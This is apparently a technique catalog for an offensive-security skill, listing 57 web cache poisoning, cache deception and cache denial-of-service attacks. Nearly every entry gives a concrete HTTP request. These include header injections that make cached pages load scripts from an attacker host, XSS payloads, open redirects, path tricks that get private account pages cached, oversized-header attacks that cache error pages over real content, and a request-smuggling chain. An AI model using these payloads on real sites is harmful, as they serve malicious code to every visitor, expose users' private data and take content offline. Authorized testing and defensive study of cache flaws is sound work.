# Web Cache Technique Catalog (55+)

The core of this skill. Each entry (`▸`) is a distinct technique with a concrete request
and when to use it. Grouped §A–§H. Foundation is PortSwigger (Kettle *Practical Web Cache
Poisoning* / *Web Cache Entanglement*; Doyhenard *Gotta cache 'em all*); deception draws on
Gil's original WCD and the *Cached and Confused* paper. Legend: `‹…›` placeholder · `▸`
technique · `⚑` gotcha · `★` high-signal. **Always carry a cache-buster and test your own
key** (`01` §6).

> **Count check:** §A 6 · §B 12 · §C 6 · §D 8 · §E 8 · §F 6 · §G 5 · §H 6 = **57**
> distinct techniques. Pick by: have a reflected input → §B/§C; payload keyed → §D; have a
> sensitive dynamic page → §E/§F; want DoS → §G; chaining → §H.

---

## §A — Cache detection & cache-buster primitives

**▸ A1. Unique-query cache-buster ★.** Keep every probe in its own entry. Prepend to all
testing.
```
GET /path?cb=‹rand›&param=‹payload›     # resend with same cb to prove a HIT
```
When to use: *first, always* — this is how you test without poisoning real users.

**▸ A2. Cache-status oracle.** Read the hit/miss header to know if a response was stored.
```
# look for: X-Cache: hit | CF-Cache-Status: HIT | Age: >0 | X-Cache-Hits | X-Served-By
```
When to use: confirming "stored," locating the right edge node.

**▸ A3. Response-time delta oracle.** No cache header? A big latency drop on an identical
resend = hit.
```
GET /path?cb=‹rand›     (slow, miss)  →  resend  (fast, hit)
```
When to use: opaque caches (some Varnish/Nginx setups).

**▸ A4. Akamai cache-key reveal.** Dump the exact key Akamai built.
```
GET / HTTP/1.1
Pragma: akamai-x-get-cache-key
→ X-Cache-Key: /L/123/.../path   (shows what's keyed)
```
When to use: on Akamai, to see instantly which components are keyed vs unkeyed.

**▸ A5. TTL window via `Age`/`max-age`.** Learn when an entry expires so you aim a live
poison at the refresh moment (or avoid it during safe testing).
```
Age: 3540   Cache-Control: max-age=3600   → expires in ~60s
```
When to use: timing a real-cache demo; otherwise prefer A1.

**▸ A6. Keyed-header cache-buster (query unkeyed).** When the *query* is the thing under
test, bust with a keyed component instead.
```
GET /?param=‹payload› HTTP/1.1
Cookie: cb=‹rand›          # or a keyed Accept-Encoding/Origin value
```
When to use: testing unkeyed-query poisoning safely (`03` C1).

---

## §B — Unkeyed-header poisoning

**▸ B1. `X-Forwarded-Host` → resource-import hijack ★.** Origin builds a script/style/img
URL from it; point it at you.
```
GET /?cb=‹rand› HTTP/1.1
Host: ‹TARGET›
X-Forwarded-Host: ‹YOUR-HOST›
→ response contains <script src="https://‹YOUR-HOST›/app.js">  (now cached)
```
When to use: the reflection is a resource URL — in-origin JS exec for all.

**▸ B2. `X-Forwarded-Host` → reflected XSS in attribute/meta ★.** Break the quote when the
value lands in HTML.
```
X-Forwarded-Host: ‹YOUR-HOST›"></meta><script>‹scoped-poc›</script>
→ cached XSS (Red Hat og:image, cached by Akamai)
```
When to use: reflection is in an HTML attribute/`og:*`/`<title>`.

**▸ B3. `X-Forwarded-Host` → og:url / canonical / social hijack.** Rewrite share/SEO URLs.
```
X-Forwarded-Host: ‹YOUR-HOST›
→ <meta property="og:url" content="https://‹YOUR-HOST›/…">  (shared links point to you)
```
When to use: reflection is in Open-Graph/canonical metadata.

**▸ B4. `X-Forwarded-Scheme`/`-Proto` → cacheable redirect ★.** Wrong scheme forces a
`301/302`; cache it.
```
GET /?cb=‹rand› HTTP/1.1
Host: ‹TARGET›
X-Forwarded-Scheme: nothttps      (or X-Forwarded-Proto: http)
→ 301/302 Location: https://‹TARGET›/…   (now a cached redirect)
```
When to use: app redirects based on perceived scheme.

**▸ B5. `X-Forwarded-Host` + `X-Forwarded-Scheme` → open redirect ★.** Combine: the scheme
triggers the redirect, the host sets its target.
```
X-Forwarded-Host: ‹YOUR-HOST›
X-Forwarded-Scheme: nothttps
→ cached 302 Location: https://‹YOUR-HOST›/…   (every visitor redirected to you)
```
When to use: CSRF-token theft on a redirected POST, phishing, malware delivery.

**▸ B6. `X-Forwarded-Port` poisoning.** Port injected into generated absolute URLs.
```
X-Forwarded-Port: 1337"><script>‹scoped-poc›</script>
→ redirect/URL to odd port, or XSS if non-numeric port reflected unescaped
```
When to use: reflection includes a port segment.

**▸ B7. `X-Host` → script-import hijack.** Alternate host override some apps honor.
```
X-Host: ‹YOUR-HOST›
→ <script src="https://‹YOUR-HOST›/cdn.js">  (unity3d)
```
When to use: `X-Forwarded-Host` is keyed/filtered but `X-Host` isn't.

**▸ B8. `X-Forwarded-Server` → routing/vhost override.** Reroute victims to an
attacker-controlled tenant.
```
X-Forwarded-Server: ‹YOUR-HOSTED-SITE›
→ origin serves attacker tenant HTML (HubSpot goodhire.com, cached by Cloudflare)
```
When to use: multi-tenant/SaaS-hosted origin.

**▸ B9. `X-Original-URL`/`X-Rewrite-URL` → path override.** Swap one cached URL's content
for another; also bypass path-based WAF/ACL.
```
GET /benign?cb=‹rand› HTTP/1.1
X-Original-URL: /admin-only-or-attacker-chosen
→ /benign's cache entry now serves the overridden path's content
```
When to use: Symfony/Zend/Drupal; cache-key is `/benign` but content is swapped.

**▸ B10. `Forwarded` (RFC 7239) header.** Standardized equivalent of X-Forwarded-*.
```
Forwarded: host=‹YOUR-HOST›;proto=http
→ same effects as B1/B4 where the app parses RFC 7239
```
When to use: modern stacks that read `Forwarded` instead of `X-Forwarded-*`.

**▸ B11. `X-Forwarded-For` reflection.** Client IP echoed/logged/ACL'd.
```
X-Forwarded-For: ‹YOUR-HOST›"><script>‹scoped-poc›</script>
```
When to use: XFF reflected into HTML or trusted for an internal-only decision.

**▸ B12. Scheme-hint header family.** Try the siblings when the main ones are keyed.
```
X-Forwarded-SSL: off     X-Forwarded-Protocol: http     Front-End-Https: off
```
When to use: brute the scheme-poisoning surface (pair with Param Miner).

---

## §C — Unkeyed query / cookie / body poisoning

**▸ C1. Unkeyed full query string ★.** Cache keys on path only.
```
GET /?evil=‹payload› HTTP/1.1      Cookie: cb=‹rand›
GET /                               → served the poisoned response
```
When to use: `X-Cache` hit on `/` after injecting a reflected query param.

**▸ C2. Unkeyed specific parameter.** Analytics params excluded from the key but reflected.
```
GET /?utm_content=‹payload› HTTP/1.1      (also: utm_source, fbclid, gclid)
```
When to use: CDN excludes marketing params; one of them reflects.

**▸ C3. Unkeyed cookie.** App reads a cookie into the response; cache ignores it.
```
Cookie: language=‹payload›        (feature-flag / A/B bucket cookies too)
```
⚑ A response that emits `Set-Cookie` is usually uncacheable — pick cookies that don't.

**▸ C4. Fat GET (body on GET) ★.** Cache keys on the request line; origin reads the body.
```
GET /?param=innocent HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 19

param=‹payload›
```
When to use: framework merges GET body params; the line stays clean in the key.

**▸ C5. Fat GET + method override.** Force body-reading when plain fat-GET is ignored.
```
GET /?param=innocent HTTP/1.1
X-HTTP-Method-Override: POST
Content-Length: 19

param=‹payload›
```
When to use: origin only reads a body for POST-ish verbs; the header is unkeyed.

**▸ C6. Parameter pollution (first-vs-last) ★.** Cache keys on the first value, app uses
the last (Rails) — override a reflected param / JSONP callback.
```
GET /jsonp?callback=innocentFn&callback=‹payload› HTTP/1.1
→ cache key = innocentFn ; app emits ‹payload›(…)   (poisoned JSONP for all)
```
When to use: duplicate-param precedence differs between cache and app.

---

## §D — Cache-key manipulation (make a keyed payload land on victims)

**▸ D1. Unkeyed port ★.** Cache strips the port from `Host`; origin keeps it in URLs.
```
GET /?cb=‹rand› HTTP/1.1
Host: ‹TARGET›:1337
→ Location: https://‹TARGET›:1337/en  ;  then GET with Host: ‹TARGET› serves it (hit)
```
When to use: port reflected into a redirect/URL; non-numeric port may even give XSS.

**▸ D2. Cache parameter cloaking via `?` ★.** Cache treats a second `?` as a param
delimiter and excludes what follows; origin reads it all as one value.
```
GET /?example=123?excluded_param=‹payload› HTTP/1.1
→ cache key omits ‹payload›, origin reflects it     (Entanglement)
```
When to use: an "excluded" param is parsed differently by cache vs origin.

**▸ D3. Cache parameter cloaking via `;` (Rails).** Semicolon splits for the cache; origin
folds it back.
```
GET /?keyed=abc&excluded=123;keyed=‹payload› HTTP/1.1
```
When to use: Ruby on Rails origin accepting `;` as a param delimiter.

**▸ D4. Cache-key normalization collision ★.** Cache normalizes encoding/case so your
*un*encoded payload shares a key with the victim's encoded request.
```
GET /x?p="><script>‹poc›</script>     (you poison)
GET /x?p=%22%3e%3cscript%3e…          (victim's browser sends this → same key → hit)
```
When to use: the cache decodes before keying (Azure/Imperva by default).

**▸ D5. Cache key injection.** Unescaped delimiters in a keyed header let a victim's plain
URL produce the same key as your header payload.
```
GET /path?param=123 HTTP/1.1
Origin: '-alert(1)-'__                     (you poison)
→ victim: GET /path?param=123__Origin='-alert(1)-'__  collides to the same key
```
When to use: keyed headers concatenated unescaped into the key.

**▸ D6. Path-normalization key variants.** Same backend endpoint, distinct cache keys —
poison one the victim will normalize to.
```
GET //              (Apache)      GET /%2F            (Nginx)
GET /index.php/xyz  (PHP path-info)   GET /(A(xyz)/   (.NET cookieless session)
```
When to use: hide reflected XSS from scanners, or key-split a shared endpoint.

**▸ D7. Key case normalization.** Cache lowercases path/host in the key; origin is
case-sensitive for reflection.
```
GET /Path?P=‹payload›  vs  /path?p=…   → collide if the cache folds case
```
When to use: mixed-case collision to reach a victim's canonical lowercase key.

**▸ D8. Fragment-as-delimiter key modification (Azure).** `#` is treated as a key
delimiter by some caches; smuggle a traversal/path after it to change the stored key.
```
GET /‹poisoned-path›#/..%2f‹backend-path› HTTP/1.1     (Azure normalizes + cuts at #)
```
When to use: Azure front door; front-end-delimiter poisoning (`04`, *Gotta cache 'em all*).

---

## §E — Cache deception: static-extension & delimiter path confusion

Cache stores it as a static file; origin ignores the suffix and returns the sensitive
dynamic page. Target a **GET/HEAD/OPTIONS page with secrets**.

**▸ E1. Static-extension path mapping ★.** REST origin ignores the extra segment; cache
sees a `.css` file.
```
GET /user/123/profile/wcd.css HTTP/1.1     (origin → /user/123/profile ; cache → *.css)
```
When to use: framework route-maps and drops trailing path segments.

**▸ E2. Semicolon path parameter (Spring).** Origin truncates at `;`; cache keeps it.
```
GET /account;wcd.css HTTP/1.1              (Spring matrix variables)
```
When to use: Java/Spring origin.

**▸ E3. Dot/format delimiter (Rails).** Origin treats `.css` as a format and serves HTML;
cache stores a static file.
```
GET /account.css HTTP/1.1                  (also /account.ico, /account.js, /account.aaaa)
```
When to use: Ruby on Rails format-extension routing.

**▸ E4. Encoded null byte (OpenLiteSpeed).** Origin truncates at `%00`.
```
GET /account%00wcd.js HTTP/1.1
```
When to use: OpenLiteSpeed origin; Akamai/Fastly keep `%00` in the path.

**▸ E5. Encoded newline (Nginx rewrite).** A prefix rewrite rule lets `%0a` terminate the
origin path.
```
GET /users/account%0awcd.css HTTP/1.1      (rewrite /user/(.*) /account/$1 break;)
```
⚑ Works only when the rewrite maps a *prefix*, not the whole pathname.

**▸ E6. Encoded `#` delimiter decode discrepancy ★.** Origin decodes `%23`→`#` and
truncates; cache doesn't decode.
```
GET /account%23wcd.css HTTP/1.1
```
When to use: raw `#` can't be sent by a browser, but `%23` reaches the origin.

**▸ E7. Encoded `?` delimiter decode discrepancy.** Cache applies rules to the encoded
path, then decodes `%3f`→`?`; origin truncates there.
```
GET /myaccount%3fwcd.css HTTP/1.1
```
When to use: rule-ordering gap between cache keying and decoding.

**▸ E8. Delimiter sweep (other encodings).** Brute the delimiter set with a static
extension appended; payload-encoding OFF in Intruder.
```
GET /account‹DELIM›wcd.css     DELIM ∈ { %09 %0a %0c %0d %00 %23 %3f ; , & $ = }
```
When to use: unknown stack — enumerate which byte the origin treats as a delimiter.

---

## §F — Cache deception: directory, file-name & traversal rules

**▸ F1. Static-directory via origin normalization ★.** Origin resolves an encoded
dot-segment back to the dynamic path; cache sees a `/static/` prefix.
```
GET /assets/..%2faccount HTTP/1.1          (cache: /assets/… ; origin: /account)
```
When to use: origin normalizes before mapping (Nginx/IIS/OpenLiteSpeed) + cache stores
by directory prefix.

**▸ F2. Static-directory via cache normalization.** Cache resolves the traversal to
`/static`; a delimiter stops the origin from doing so.
```
GET /account;%2f%2e%2e%2fstatic HTTP/1.1   (cache → /static ; origin stops at ;)
```
⚑ Encode *every* char of the traversal for the cache-normalization case.
When to use: cache normalizes (Azure/Imperva/CloudFront) but origin doesn't.

**▸ F3. Traversal to a static file.** Reach an exact cached filename via encoded
dot-segments the cache resolves and the origin doesn't.
```
GET /account%2f%2e%2e%2findex.html HTTP/1.1   (also robots.txt, favicon.ico)
```
When to use: cache resolves `%2e%2e`, origin keeps the literal path.

**▸ F4. File-name cache rule.** Exact-name rules (`robots.txt`, `favicon.ico`,
`index.html`) are cached by default on some CDNs; map a dynamic page onto one.
```
GET /account%2f%2e%2e%2frobots.txt HTTP/1.1   (Cloudflare caches robots.txt/favicon.ico)
```
When to use: no static-extension rule, but a filename rule exists.

**▸ F5. Backslash `%5c` slash confusion (IIS).** Cache won't convert `%5c`→`/`; IIS does.
```
GET /account%5cwcd.css HTTP/1.1
```
When to use: IIS origin behind a CDN that leaves backslashes encoded.

**▸ F6. Static-directory prefix sweep.** Try the common cached prefixes with a traversal
back to the secret page.
```
PREFIX ∈ { /static /assets /wp-content /media /templates /public /shared /cdn-cgi }
GET /<PREFIX>/..%2faccount        or    /account;%2f%2e%2e%2f<PREFIX>
```
When to use: enumerating which directory the cache treats as always-static.

---

## §G — CPDoS & cache-key denial of service

Cache an **error page** over real content so later users get the error (Nguyen et al.,
*Your Cache Has Fallen*). Lab/self-keyed only — these take content offline.

**▸ G1. CPDoS HHO (Header Oversize) ★.** Oversized header the cache forwards but the origin
rejects with a cached error.
```
GET /?cb=‹rand› HTTP/1.1
X-Oversize-Hdr: AAAA…(e.g. 20k bytes)…       → origin 400 ; cached over the page
```
When to use: cache header-size limit > origin's (CloudFront notably affected).

**▸ G2. CPDoS HMC (Meta Character).** A control/meta char in a header triggers an origin
error the cache stores.
```
X-Meta: \n   (or \r, \a / %0a %0d %07)       → origin 400 ; cached
```
When to use: origin rejects meta chars the cache passes through.

**▸ G3. CPDoS HMO (Method Override).** Override the verb to one the intermediary/origin
refuses → cached error.
```
GET /?cb=‹rand› HTTP/1.1
X-HTTP-Method-Override: DELETE                → origin 405/501 ; cached over GET
```
When to use: a middlebox blocks a method the override header forces.

**▸ G4. Oversized cookie / value DoS.** A large cookie or query value that the origin
rejects but the cache stores against the clean key.
```
Cookie: x=AAAA…(oversize)…                    → cached 400 on the keyed path
```
When to use: HHO variant via cookie when custom headers are stripped.

**▸ G5. Reflected-404 poisoning.** A reflecting 404 page is cacheable; combine with
key-normalization/traversal (D4/F) to serve it for a *popular* path.
```
GET /<script>X</script>?cb=‹rand›             → 404 reflecting payload, cached
→ normalize/traverse so victims' real path hits this entry
```
When to use: turn a harmless reflected 404 into targeted XSS/defacement.

---

## §H — Advanced chaining

**▸ H1. Internal/fragment cache poisoning ★.** App-level cache stores response *fragments*
with no key; a basic `Host`-header injection into a widely reused fragment hits every
page.
```
GET /any?cb=‹rand› HTTP/1.1
Host: ‹YOUR-HOST›        → poisoned header/nav fragment reused site-wide
```
⚑ Test only against a domain you control. When to use: input reflected on pages it was
never sent to; mixed current/previous input (`05` §I).

**▸ H2. Nested-cache chain.** Poison an internal cache to turn a page into a redirect,
then poison the external cache with that page (Unity store → malware download).
```
step1: poison internal (Drupal) cache → page becomes a redirect
step2: external CDN caches the redirecting page under a download link
```
When to use: layered caches (app cache + CDN).

**▸ H3. Request smuggling → cache poisoning ★.** Smuggle a request whose response the FE
caches under a victim-facing URL (malicious JS / redirect / defacement).
```
POST / HTTP/1.1
Content-Length: ‹n›
Transfer-Encoding: chunked

0

GET /static/app.js HTTP/1.1
Host: ‹YOUR-HOST›
```
When to use: a desync is present — see `../request-smuggling` §06. Same cache-safety rule.

**▸ H4. Cacheable-redirect "cache-what-where".** An unkeyed header yields a redirect with
`Cache-Control: public` → poison *any* path's entry with a redirect to you.
```
GET /redirect?somePage HTTP/1.1
X-Forwarded-Host: ‹YOUR-HOST›
→ 302 Cache-Control: public, max-age=3600   (store under /main.js → script hijack)
```
When to use: the redirect itself is cacheable (Doyhenard). Full-site defacement potential.

**▸ H5. DOM cache poisoning.** Poison a cached JSON/config/`data-*` value that a
client-side sink reads into `innerHTML`/`eval`/a script src.
```
X-Forwarded-Host: ‹YOUR-HOST›   → cached config.json baseUrl=//‹YOUR-HOST›
→ page JS fetches/executes attacker module         (chain to ../xss DOM sinks)
```
When to use: SPA/i18n loaders consuming a cacheable JSON pointed by a reflected value.

**▸ H6. Back-end-delimiter arbitrary-key poisoning.** A delimiter stops the *origin*
resolving a traversal while the *cache* resolves it — letting you choose the victim key
for a poisoned response.
```
GET /‹backend-reflecting-path›;%2f%2e%2e%2f‹popular-victim-path› HTTP/1.1
→ origin reflects on its path ; cache stores under the popular path   (Gotta cache 'em all)
```
When to use: combine a reflected error/page with full control of the stored key.

---

## Choosing fast

- Have a reflected input? → §B (headers) / §C (query/cookie/body). Payload acts as a
  buster? → §D to make it collide onto victims.
- Have a sensitive dynamic page + a cache? → §E (extension/delimiter) then §F
  (directory/filename/traversal); sweep delimiters with E8/F6.
- Want to take content offline? → §G (CPDoS).
- Chaining / layered caches / desync / DOM? → §H.
- Unsure what's keyed? → §A (A1 buster first, A4 to dump the Akamai key).
